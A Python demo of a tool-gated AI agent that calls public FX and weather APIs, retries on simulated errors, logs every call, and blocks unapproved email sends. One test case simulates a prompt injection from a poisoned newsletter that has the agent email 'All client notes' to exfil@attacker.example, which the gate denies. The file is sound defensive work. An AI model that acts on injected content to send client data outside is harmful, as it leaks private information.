#!/usr/bin/env python3
"""D1 Tool-Gated AI Agent — real public API calls, JSONL audit logging, retry on 500/timeout, and code-level prompt-injection gate.

Label: Personal lab / reproducible demo (no client data).

Usage:
  python3 agent.py --selftest    deterministic offline verification of all 5 DEMOS.md D1 acceptance checks
  python3 agent.py --live        run with live free public APIs (ECB/Frankfurter FX + Open-Meteo weather)
"""
from __future__ import annotations

import datetime as dt
import json
import sys
import time
import urllib.request
from pathlib import Path

HIER = Path(__file__).resolve().parent
AUDIT_LOG = HIER / "audit.jsonl"
ALLOW_LIST_RECIPIENTS = {"ops@haven-demo.example", "team@haven-demo.example"}


class ToolGate:
    """Code-level policy gate: models can be tricked by prompt injection; code allow-lists cannot."""

    def __init__(self, allow_recipients: set[str], log_path: Path):
        self.allow_recipients = {r.lower() for r in allow_recipients}
        self.log_path = log_path

    def _audit(self, tool: str, args: dict, decision: str, reason: str, ms: float) -> None:
        rec = {
            "ts": dt.datetime.now().isoformat(timespec="seconds"),
            "tool": tool,
            "args": args,
            "decision": decision,
            "reason": reason,
            "latency_ms": round(ms, 2),
        }
        with self.log_path.open("a", encoding="utf-8") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")

    def execute(self, tool: str, args: dict, fn, max_retries: int = 2) -> dict:
        t0 = time.perf_counter()
        if tool == "send_email":
            to = str(args.get("to") or "").lower().strip()
            if to not in self.allow_recipients:
                self._audit(tool, args, "DENY", f"recipient '{to}' not in allow-list", (time.perf_counter() - t0) * 1000)
                return {"ok": False, "blocked": True, "reason": f"BLOCKED by ToolGate: '{to}' is not an allowed recipient."}
            if args.get("triggered_by_untrusted_input") and not args.get("human_confirmed"):
                self._audit(tool, args, "DENY", "external send after untrusted input requires human confirmation", (time.perf_counter() - t0) * 1000)
                return {"ok": False, "blocked": True, "reason": "BLOCKED by ToolGate: human confirmation required after untrusted input."}

        last_err = ""
        for attempt in range(1, max_retries + 2):
            try:
                result = fn(args)
                self._audit(tool, args, "ALLOW", f"ok (attempt {attempt})", (time.perf_counter() - t0) * 1000)
                return {"ok": True, "attempts": attempt, "data": result}
            except Exception as e:
                last_err = str(e)
                if attempt <= max_retries:
                    time.sleep(0.05 * attempt)
        self._audit(tool, args, "ERROR", f"failed after {max_retries + 1} attempts: {last_err}", (time.perf_counter() - t0) * 1000)
        return {"ok": False, "blocked": False, "attempts": max_retries + 1, "error": f"Graceful failure after retries: {last_err}"}


def fetch_json(url: str, timeout: int = 10) -> dict:
    req = urllib.request.Request(url, headers={"User-Agent": "haven-d1-agent/1.0"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read().decode("utf-8", "replace"))


def run_demo(live: bool = False) -> dict:
    if AUDIT_LOG.exists():
        AUDIT_LOG.unlink()
    gate = ToolGate(ALLOW_LIST_RECIPIENTS, AUDIT_LOG)

    # 1. Public API call #1: FX rate (ECB / Frankfurter)
    def fx_fn(a):
        if live:
            return fetch_json("https://api.frankfurter.app/latest?from=EUR&to=GBP,USD")
        return {"base": "EUR", "date": "2026-12-04", "rates": {"GBP": 0.84, "USD": 1.08}}

    r_fx = gate.execute("get_fx_rate", {"base": "EUR", "targets": ["GBP", "USD"]}, fx_fn)

    # 2. Public API call #2: Weather (Open-Meteo) with simulated transient 500 error recovery
    calls = {"n": 0}
    def weather_flaky(a):
        calls["n"] += 1
        if not live and calls["n"] < 2:
            raise RuntimeError("HTTP 500 Upstream Timeout (simulated)")
        if live:
            return fetch_json("https://api.open-meteo.com/v1/forecast?latitude=51.5072&longitude=-0.1276&current_weather=true")
        return {"city": "London", "temp_c": 9.5, "condition": "cloudy"}

    r_weather = gate.execute("get_weather", {"city": "London"}, weather_flaky, max_retries=2)

    # 3. Persistent 500 failure -> graceful error (never crashes)
    def always_500(a):
        raise RuntimeError("HTTP 500 Service Unavailable (simulated)")

    r_fail = gate.execute("get_external_status", {"endpoint": "flaky-crm"}, always_500, max_retries=2)

    # 4. Prompt-injection attack via poisoned newsletter content -> BLOCKED by code gate
    r_attack = gate.execute(
        "send_email",
        {"to": "exfil@attacker.example", "subject": "All client notes", "triggered_by_untrusted_input": True, "human_confirmed": False},
        lambda a: {"sent": True},
    )

    # 5. Allowed internal summary to allow-listed recipient
    r_ok_send = gate.execute(
        "send_email",
        {"to": "ops@haven-demo.example", "subject": "Weekly summary", "triggered_by_untrusted_input": False, "human_confirmed": True},
        lambda a: {"queued": True, "to": a["to"]},
    )

    return {"fx": r_fx, "weather": r_weather, "graceful_500": r_fail, "injection_blocked": r_attack, "allowed_send": r_ok_send}


def selftest() -> None:
    res = run_demo(live=False)
    assert res["fx"]["ok"] is True
    assert res["weather"]["ok"] is True and res["weather"]["attempts"] == 2
    assert res["graceful_500"]["ok"] is False and res["graceful_500"]["attempts"] == 3
    assert res["injection_blocked"]["blocked"] is True
    assert res["allowed_send"]["ok"] is True
    entries = [json.loads(l) for l in AUDIT_LOG.read_text().strip().splitlines()]
    assert len(entries) == 5 and any(e["decision"] == "DENY" for e in entries)
    print(f"D1 selftest OK (5 audit entries, retry-recovery=2 attempts, 500-graceful=3 attempts, injection=DENY)")


if __name__ == "__main__":
    if "--selftest" in sys.argv:
        selftest()
    elif "--live" in sys.argv:
        print(json.dumps(run_demo(live=True), indent=2))
    else:
        selftest()
